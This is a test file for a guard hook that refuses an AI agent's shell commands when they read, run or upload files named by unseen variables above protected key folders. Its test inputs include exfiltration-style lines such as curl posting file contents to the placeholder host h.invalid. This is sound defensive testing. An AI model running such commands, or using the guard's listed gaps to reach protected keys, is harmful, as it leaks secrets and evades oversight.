import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { mkdirSync, mkdtempSync, realpathSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { selfGuardReason } from '../src/hooks/self-guard.ts'
import { paths } from '../src/store.ts'

/** A value that the line does not show names a place: above a folder the guard keeps, reading it is refused as writing it is. Lines are only judged; none is run. */

const root = realpathSync(mkdtempSync(join(tmpdir(), 'un-')))
/** A folder with a key folder below it, and one with nothing kept below. */
const above = join(root, 'above')
const away = join(root, 'away')
const keys = join(above, 'agent-keys')
const state = join(root, 'st')
// The folder with the key folder below is the top of a work tree.
for (const folder of [keys, state, join(above, 'notes'), join(away, 'notes'), join(above, '.git')]) mkdirSync(folder, { recursive: true })
writeFileSync(join(keys, 'one'), 'made-up')
for (const folder of [above, away]) writeFileSync(join(folder, 'list.txt'), 'notes/a\n')
const judged = (cwd: string, command: string): string | null =>
  selfGuardReason({ tool_name: 'Bash', cwd, tool_input: { command } }, paths(state), { isStoreGuarded: true, isRuntimeGuarded: true, keys: { dirs: [keys], launchers: [] }, refusesUnknownTargets: true })

/** Each line reads, copies, lists or runs a place that a value not shown names. */
const UNSEEN = [
  'cat "$X"', 'cat -- "$X"', 'cat $X', 'head "$X"', 'tail -n 3 "$X"', 'ls "$X"', 'wc -l "$X"', 'stat "$X"', 'od "$X"', 'base64 "$X"', 'sha256sum "$X"', 'diff notes/a "$X"', 'sort "$X"',
  'grep a "$X"', 'grep -e a "$X"', 'rg a "$X"', 'sed -n 1p "$X"', 'awk "{print}" "$X"', 'find "$X" -type f', 'cp "$X" /tmp/o', 'cat < "$X"', 'wc -l <"$X"', 'echo "$(< "$X")"',
  'x=$(date); cat "$x"', 'cat "$(date)"', 'cat "$1"', 'for f in "$@"; do cat "$f"; done', 'read -r f < list.txt; cat "$f"','cd "$D" && cat "$X"', 'cd "$D" && cat "notes/$X"',
  // The written part in front of the value names the folder that counts.
  'cat "./$X"', 'cat "../above/$X"', 'cat "$PWD/$X"', 'D=.; cat "$D/$X"',
  // Places that are no plain operand.
  'source "$X"', 'bash "$X"', 'python3 "$X"', 'python3 -c "print(open(\'$X\').read())"', 'grep -f "$X" notes/a', 'curl -d @"$X" http://h.invalid/u', 'curl "file://$X"', 'curl -T "$X" http://h.invalid/u',
  'git add "$X"', 'git diff --no-index "$X" notes/a', 'test -f "$X" && cat "$X"',
  // Only two substitutions are known for what they give.
  'X=$(date); cat "$X"', 'X=$(mktemp); X=$(date); cat "$X"', 'X=$(mktemp); read -r X < list.txt; cat "$X"', 'X=$(mktemp -u "x-XXXXXX"); cat "$X"',
  // A file of a folder that a program lists, where the folder has something kept below; and what such a program prints that is no such file.
  'for f in $(find . -type f); do cat "$f"; done', 'f=$(grep -rln made . | head -1); cat "$f"', 'cat "$(find . -type f | head -1)"', 'for f in $(find notes) "$Y"; do cat "$f"; done',
  'f=$(find notes); f=$(date); cat "$f"', 'f=$(cd .. && find notes); cat "$f"', 'f=$(find notes | sed "s#^#../#"); cat "$f"', 'f=$(grep -rh made notes); cat "$f"',
  'p() { :; }; for f in $(find . -type f); do cat "$f"; done', 'p() { :; }; for f in $(find notes); do cat "./$f"; done',
  'f=$(find notes)/../../x; cat "$f"', 'f=$(find notes; tail -n 1 notes/a); cat "$f"', 'cat "$(grep -h notes list.txt)"', 'f=$(find notes); f+="/$Y"; cat "$f"',
  // What takes the names of a list takes a value that is not shown the same way.
  'cat list.txt | xargs cat "$X"', 'cat list.txt | parallel cat "$X"', 'for d in notes "$Y"; do find "$d" -type f | xargs cat; done',
  // The words behind a call are seen only where the line shows them.
  'f() { cat "$1"; }', 'f() { cat "$1"; }; f "$Y"', 'f() { cat "$1"; }; f notes/a; f "$(date)"', 'ls notes/a; cat "$1"', 'N=$D/x; cat "$N"',
  // The values of a loop and of a list reach the words behind a call too.
  'f() { cat "$1"; }; for n in a "$Y"; do f "notes/$n"; done', 'f() { cat "$1"; }; for a b in notes/a "$Y"; do f "$b"; done',
  'f() { cat "$1"; }; a=(\nnotes/a\n"$Y"\n)\nfor x in "${a[@]}"; do f "$x"; done', 'f() { for x in "$@"; do cat "$x"; done; }; f notes/a "$Y"',
]

/** A value that the line or the session gives, or a word that only says how a program is to work, names no place; nor does one behind a folder with nothing kept below. */
const SEEN = [
  'cat "notes/$X"', 'cat notes/"$X"', 'cd "$D" && cat notes/a', 'X=$(mktemp); cat "$X"', 'X="$(mktemp -d)"; cat "$X/a"', 'X=$(git rev-parse --show-toplevel); cat "$X/notes/a"',
  'r=$(git rev-parse --show-toplevel 2>/dev/null); cat "$r/notes/a"', 'curl -d "$BODY" http://h.invalid/u', 'bash -c "echo $X"', 'python3 -c "print(1)" "$X"',
  'echo "$X"', 'printf "%s\\n" "$X"', 'test -n "$X"', '[ -z "$X" ] && echo empty', 'export Y="$X"', 'grep "$X" notes/a', 'grep -e "$X" notes/a', 'rg "$X" notes', 'sed -n "$N"p notes/a',
  'head -n "$N" notes/a', 'tail -c "$N" notes/a', 'sort -k "$N" notes/a', 'cut -d "$D" -f 1 notes/a','cat "$HOME/nothing-here"', 'cat "$PWD/notes/a"', 'cat "$TMPDIR/nothing-here"',
  'X=notes/a; cat "$X"', 'for f in notes/a notes/b; do cat "$f"; done', 'N=$HOME/nothing-here; cat "$N"', 'N=$TMPDIR; cat "$N/nothing-here"', 'N=$PWD/notes; cat "$N/$X"',
  'for f in $(find notes -type f); do cat "$f"; done', 'f=$(grep -rln made notes | head -1); cat "$f"', 'cat "$(find notes -type f | head -1)"', 'for f in $(find notes) notes/a; do cat "$f"; done',
  // Where the line leaves the folder unknown, the files of a folder named from it are not seen, as for the names of a list.
  'p() { :; }; for f in $(find notes -type f); do cat "$f"; done', 'S=notes; cd "$S" && true; cat "$(find notes -type f | head -1)"',
  'f() { cat "$1"; }; f notes/a','function g { head "$2"; }; g x notes/a', 'f() { local d="$1"; ls "$d"; }; f notes', 'p() { cat "$1"; }; for n in a b; do p "notes/$n"; done',
  // A line that stands for what takes the names of a list is judged with the values of the line it comes from.
  'for d in notes; do find "$d" -type f | xargs cat; done', 'D=notes; find "$D" -type f | xargs cat', 'X=$(mktemp); cat list.txt | xargs cat "$X"',
  'X=$(mktemp -d "$TMPDIR/x-XXXXXX"); cat "$X/a"', 'X=$(mktemp -q notes/x-XXXXXX); cat "$X"', 'n=1; X=$(mktemp); Y=$n; cat "$X"', 'grep foo <<< "$X"', 'wc -l <<< "$out"', 'cat notes/a > /dev/null; echo $?', 'cat notes/a', 'ls', 'git status', 'git commit -m "$msg"', 'kill "$pid"', 'sleep "$n"',
  // The values of a loop and of a list reach the words behind a call, and those reach a loop and a list again.
  'f() { cat "$1"; }; for a b in notes/a notes/b; do f "$a"; f "$b"; done', 'f() { cat "$1"; }\nfor n in a\n  b; do f "notes/$n"; done',
  'f() { cat "$1"; }; a=(\nnotes/a\nnotes/b\n)\nfor x in "${a[@]}"; do f "$x"; done', 'a=(\nnotes/a\n)\nfor x in "${a[@]}"; do cat "$x"; done',
  'f() { for x in "$@"; do cat "$x"; done; }; f notes/a notes/b', 'f() { for x in "$1" notes/b; do cat "$x"; done; }; f notes/a', 'f() { a=(\n"$1"\n); cat "${a[@]}"; }; f notes/a',
]

describe('a place that a value not shown names', () => {
  it('is refused above a folder the guard keeps', () => {
    for (const line of UNSEEN) assert.notEqual(judged(above, line), null, line)
  })

  it('is judged from the folders that are known where the line runs a file in its shell or defines a function', () => {
    for (const line of ['. .venv/bin/activate; cat "$X"', 'source env.sh && ls "$X"', 'f() { ls; }; cat "$X"', 'function g { :; }; head "$X"', '. ./env; cd notes && cat "$X"']) {
      assert.equal(judged(away, line), null, line)
      assert.notEqual(judged(above, line), null, line)
    }
  })

  it('stays refused where the folder is lost in another way too', () => {
    for (const line of ['. ./env; cd "$D" && cat "$X"', 'f() { :; }; cd "$D"; cat "$X"', 'f() { cd "$D"; }; f; cat "$X"', '. ./env; eval ls; cat "$X"', '. ./env; popd; cat "$X"', '. ./env; cd -; cat "$X"', '. ./env; cd ../a*; cat "$X"', '. ./env; cd ~nobody; cat "$X"', '. ./env; cd ../above; cat "$X"'])
      assert.notEqual(judged(away, line), null, line)
  })

  it('is answered as before where nothing kept is below', () => {
    for (const line of ['cat "$X"', 'ls "$X"', 'grep a "$X"', 'cat < "$X"', 'x=$(date); cat "$x"', 'head "$X"']) assert.equal(judged(away, line), null, line)
  })

  it('is refused from anywhere where the written part names a folder with something kept below', () => {
    for (const line of [`cat "${above}/$X"`, 'cat "../above/$X"', 'ls ../above/"$X"', `D=${above}; cat "$D/$X"`, 'p() { :; }; for f in $(find ../above -type f); do cat "$f"; done', `p() { :; }; cat "$(find ${above} -type f | head -1)"`]) assert.notEqual(judged(away, line), null, line)
  })

  it('leaves alone what names no place, and a value that is shown', () => {
    for (const folder of [above, away]) for (const line of SEEN) assert.equal(judged(folder, line), null, line)
  })

  it('answers for any name of a variable and any length of a word', () => {
    for (const line of ['cat "$*"', 'cat "$@"', 'cat "$#$*/a"', `cat "$${'n'.repeat(100_000)}"`]) assert.notEqual(judged(above, line), null, line.slice(0, 40))
    for (const line of [`cat < ${'b'.repeat(100_000)}`, `wc -l <<< '${'b '.repeat(200_000)}'`, `head < "${'b.'.repeat(100_000)}"`]) assert.doesNotThrow(() => judged(away, line), line.slice(0, 40))
  })

  it('reads a file that the input comes from in each way it is written', () => {
    for (const line of ['wc -l < "$X"', "wc -l <'$X'", 'wc -l <  $X', 'cat notes/a; wc -l < "$X"']) assert.notEqual(judged(above, line), null, line)
    for (const line of ['wc -l <<< "$X"', 'cat <<< $X', 'wc -l <<<"$X" < notes/a']) assert.equal(judged(above, line), null, line)
  })

  it('judges the lines that a read takes by where the line shows them to come from', () => {
    for (const line of ['find notes -type f | while read f; do cat "$f"; done', 'find notes -type f | while IFS= read -r f; do cat "$f"; done', 'find notes -type f -print0 | while IFS= read -r -d "" f; do cat "$f"; done', 'git ls-files notes | while read f; do cat "$f"; done',
      'grep -rl a notes | while read f; do cat "$f"; done', 'echo notes/a | while read f; do cat "$f"; done', 'while read f; do cat "$f"; done <<< notes/a', 'while read f; do cat "$f"; done <<EOF\nnotes/a\nEOF']) {
      assert.equal(judged(above, line), null, line)
      assert.equal(judged(away, line), null, line)
    }
    assert.equal(judged(away, 'while read f; do cat "$f"; done < <(find notes -type f)'), null)
    for (const line of ['find ../above -type f | while read f; do cat "$f"; done', 'while read f; do cat "$f"; done < <(find ../above -type f)']) assert.notEqual(judged(away, line), null, line)
    for (const line of ['find . -type f | while read f; do cat "$f"; done', 'find . -type f | while read f; do cat "$f"; done; grep a <<< notes/a', 'while read f; do cat "$f"; done < list.txt', 'cat list.txt | while read f; do cat "$f"; done', 'node gen.js | while read f; do cat "$f"; done',
      'find notes -type f | while read f; do cat "$f"; done < list.txt', 'echo "$Y" | while read f; do cat "$f"; done', 'while read f; do cat "$f"; done <<< "$Y"', 'while read f; do cat "$f"; done <<EOF\n$Y\nEOF', 'read f; cat "$f"', 'read -u 3 f <<< notes/a; cat "$f"', 'printf -v f %s "$Y"; cat "$f"',
      'find notes | while read f; do cat "$f"; done; read f < list.txt; cat "$f"', 'while read f; do cat "$f"; done < <(node gen.js)', 'while read f; do cat "$f"; done < <(find . -type f)']) assert.notEqual(judged(above, line), null, line)
  })

  it('takes no value of an option that is no file for a file', () => {
    for (const line of ['rsync -a --exclude "$E" notes/ /tmp/o', 'rsync -a --include "$E" notes/ /tmp/o', 'rsync -a -e "$E" notes/ /tmp/o', 'rsync -a --bwlimit "$E" notes/ /tmp/o', 'rsync -a --filter "$E" notes/ /tmp/o', 'scp -P "$PORT" notes/a /tmp/o', 'scp -o "$O" notes/a /tmp/o',
      'ls -I "$E" notes', 'ls -w "$N" notes', 'ls -D "$E" notes', 'diff -I "$E" notes/a notes/a', 'diff --label "$E" notes/a notes/a', 'diff -U "$N" notes/a notes/a', 'less -p "$E" notes/a', 'unzip -P "$E" notes/a.zip', 'cmp -n "$N" notes/a notes/a',
      'head --lines "$N" notes/a', 'tail --bytes "$N" notes/a', 'sort --key "$N" notes/a', 'cut --fields "$N" notes/a', 'base64 -w "$N" notes/a', 'od -N "$N" notes/a', 'strings -n "$N" notes/a', 'nl -w "$N" notes/a', 'python3 -W "$E" notes/a.py', 'bash -o "$E" notes/a.sh', 'awk 1 n="$N" notes/a',
      'curl -d "a=<b>$T</b>" http://h.invalid/u', 'curl -d "u=@$H" http://h.invalid/u', 'curl --data-raw "@$H" http://h.invalid/u', 'curl -H "X: a=<$T" http://h.invalid/u', 'curl --form-string "a=@$H" http://h.invalid/u']) assert.equal(judged(above, line), null, line)
    for (const line of ['scp -i "$K" notes/a /tmp/o', 'curl -d "@$H" http://h.invalid/u', 'curl --data-binary @"$H" http://h.invalid/u', 'curl --data="@$H" http://h.invalid/u', 'curl -F "f=@$H" http://h.invalid/u', 'curl -F "f=<$H" http://h.invalid/u', 'curl -Ff=@"$H" http://h.invalid/u', 'curl --form=f=@"$H" http://h.invalid/u',
      'curl --data-urlencode "f@$H" http://h.invalid/u', 'curl -H @"$H" http://h.invalid/u', 'rsync -a --exclude-from "$E" notes/ /tmp/o', 'diff -X "$E" notes notes', 'python3 -W ignore "$E"', 'bash -o pipefail "$E"', 'bash -eo pipefail "$E"', 'perl -W "$E"', 'awk 1 "$E"']) assert.notEqual(judged(above, line), null, line)
  })

  it('does not follow a folder that a value gives where the line defines a function', () => {
    for (const line of ['f() { cd "$1"; }; f ../above; cat "$X"', 'function g { cd "$2"; }; g x ../above; cat "$X"', 'g() { local d="$1"; cd "$d"; }; g ../above; cat "$X"']) assert.notEqual(judged(away, line), null, line)
    for (const line of ['f() { :; }; cd "$HOME/nothing-here" && cat "$X"', 'D=notes; . ./env; cd "$D" && cat "$X"']) assert.equal(judged(away, line), null, line)
  })

  it('holds each condition under which a value counts as not shown', () => {
    for (const line of ['printf -v f %-9s "$Y"; cat "$f"', 'cat list.txt | while read f; do cat "$f"; done; grep a <<< notes/a', 'read f; cat "$f"; grep a <<< notes/a', 'f=$(find notes; sort); cat "$f"', 'X=$(mktemp)x; cat "$X"',
      'python3 -c "print(open(\'notes/$X\').read())"', 'grep --file "$X" notes/a']) assert.notEqual(judged(above, line), null, line)
    for (const line of ['while read f; do cat "$f"; done < <(find ../st -type f)', 'while read f; do cat "$f"; done < <(git ls-files ../above)', 'git ls-files ../above | while read f; do cat "$f"; done; grep a <<< notes/a', 'for f in $(git ls-files ../above); do cat "$f"; done',
      'f=$(git ls-files ../above | head -1); cat "$f"', '. ./env; cd zz* && cat "$X"', 'cat "/$X"', 'cat ../aw*/"$X"']) assert.notEqual(judged(away, line), null, line)
  })

  it('takes no value of the session for a name that the line fills from what it does not show', () => {
    for (const line of ['read -r HOME < list.txt; cat "$HOME/a"', 'mapfile HOME < list.txt; cat "$HOME"', 'printf -v TMPDIR %s "$Y"; cat "$TMPDIR/a"', 'for HOME in "$Y"; do cat "$HOME/a"; done']) assert.notEqual(judged(above, line), null, line)
  })

  it('judges a value of the session that a read takes from a text of the line', () => {
    for (const line of ['read -r f <<< "$HOME/nothing-here"; cat "$f"', 'while read f; do cat "$f"; done <<EOF\n$HOME/nothing-here\nEOF']) for (const folder of [above, away]) assert.equal(judged(folder, line), null, line)
  })

  it('takes a new file for one of the temporary folder, and no word for a value that the shell does not fill', () => {
    for (const line of ['X=$(mktemp -d); cat "$X/$Y"', "cat '$X'"]) assert.equal(judged(above, line), null, line)
  })

  it('takes the top of the work tree for the folder that holds it', () => {
    assert.notEqual(judged(join(above, 'notes'), 'r=$(git rev-parse --show-toplevel); cat "$r/$X"'), null)
  })

  it('is judged by each folder that braces make, for every kind of command that names a place', () => {
    const kinds = [
      ...['cat', 'tac', 'head', 'tail -n 3', 'less', 'more', 'file', 'ls', 'wc -l', 'stat', 'od', 'xxd', 'hexdump', 'strings', 'nl', 'base64', 'sha256sum', 'shasum', 'sort', 'uniq', 'cut -f 1', 'paste', 'comm notes/a', 'diff notes/a', 'cmp notes/a', 'zip /tmp/o.zip', 'unzip', 'tar -cf /tmp/o.tar',
        'grep a', 'grep -e a', 'grep -f', 'rg a', 'sed -n 1p', 'awk 1', 'source', '.', 'bash', 'python3', 'node', 'curl -T', 'curl -K', 'git add', 'git hash-object', 'git diff --no-index notes/a', 'cat <', 'wc -l <'].map((front) => `${front} P`),
      'find P -type f', 'cp P /tmp/o', 'scp P /tmp/o', 'rsync -a P /tmp/o', 'ln P /tmp/o', 'ditto P /tmp/o', 'curl -T P http://h.invalid/u', 'curl -d @P http://h.invalid/u', 'curl -F f=@P http://h.invalid/u', 'curl file://P', 'cat list.txt | xargs cat P', 'cat notes/a P',
    ]
    for (const kind of kinds) {
      const line = (place: string): string => kind.replace('P', () => place)
      for (const place of ['{notes,../above}/$X', '{../above,notes}/$X', '{../above/$X,notes/a}', '../{notes,a{x,bove}}/$X/one', '../{a..b}bove/$X']) {
        assert.notEqual(judged(away, line(place)), null, line(place))
        assert.notEqual(judged(above, line(place)), null, line(place))
      }
      // With nothing kept below any of the folders, the answer is the one of a folder that is written out. The guard of the keys reads the field of a form by its own rule.
      if (!kind.includes('=@P')) for (const folder of [above, away]) for (const place of ['{notes,notes/b}/$X', 'notes/{a,$X}', 'notes/{a..c}/"$X"']) assert.equal(judged(folder, line(place)) === null, judged(folder, line('notes/$X')) === null, line(place))
    }
    for (const place of ['{notes,notes/b}/$X', 'notes/{a,$X}', 'notes/{a..c}/"$X"', 'notes/$X{a,b}']) for (const use of ['cat', 'head', 'grep a', 'bash', 'curl -T', 'git add', 'cat <', 'find']) assert.equal(judged(above, `${use} ${place}`), null, `${use} ${place}`)
  })

  it('may be any file where braces make more words than are read, also in a session with no keys', () => {
    const storeOnly = (command: string): string | null => selfGuardReason({ tool_name: 'Bash', cwd: away, tool_input: { command } }, paths(state), { isStoreGuarded: true, isRuntimeGuarded: true, keys: null, refusesUnknownTargets: true })
    // The folder above `away` has the store below it.
    for (const line of ['cat {{1..300},../$X}', 'grep {{1..300},../$X}', 'for d in {1..300}; do cat "$d/$X"; done', 'cat notes/$X{1..300}']) assert.notEqual(storeOnly(line), null, line)
    for (const line of ['cat {{1..3},notes/$X}', 'grep {{1..3},notes/$X}', 'for d in {1..3}; do cat "$d/$X"; done', 'cat notes/$X{1..3}', 'cat notes/{1..300}', 'python3 -c "print(1, \'$N{1..300}\')"']) assert.equal(storeOnly(line), null, line)
  })

  it('is judged by a folder whose own name has braces in it, where they stand in quotes', () => {
    const named = join(root, '{a,b}')
    mkdirSync(join(named, 'own-keys'), { recursive: true })
    const line = 'cat "../{a,b}/$X"'
    const withKeys = (dir: string): string | null => selfGuardReason({ tool_name: 'Bash', cwd: away, tool_input: { command: line } }, paths(state), { isStoreGuarded: true, isRuntimeGuarded: true, keys: { dirs: [dir], launchers: [] }, refusesUnknownTargets: true })
    assert.notEqual(withKeys(join(named, 'own-keys')), null)
    assert.equal(withKeys(keys), null)
  })

  it('is judged by the braces that a value of the line holds, and by none that stand in quotes for a text', () => {
    for (const line of ['for d in {notes,../above}; do cat "$d/$X"; done', 'for d in ../{notes,above}; do head "$d/$X"; done', 'cat {-n,../above/$X}', 'cat {notes/a,../above/$X}', 'grep {a,../above/$X}', 'curl {-T,../above/$X} http://h.invalid/u', 'nice cat {notes/a,../above/$X}', 'cat {../above,notes}/"$X"', 'cat < {notes/a,../above/$X}', 'cat {{1..300},../above/$X}', 'grep {{1..300},../above/$X}']) assert.notEqual(judged(away, line), null, line)
    for (const line of ['for d in {notes,notes/b}; do cat "$d/$X"; done', 'awk "{print 1,$N}" notes/a', 'sed -n "{p,$N}" notes/a', 'curl -d "{\\"a\\":1,\\"b\\":$N}" http://h.invalid/u', 'cat {notes/a,notes/b}', 'echo {a,$X}']) assert.equal(judged(above, line), null, line)
  })

  it('names the variable and the way out', () => {
    assert.match(judged(above, 'cat "$X"') ?? '', /^it names a place by `\$X`.*write the value in the line/)
    assert.match(judged(above, 'cat "$(date)"') ?? '', /^it names a place by the output of a command/)
  })
})
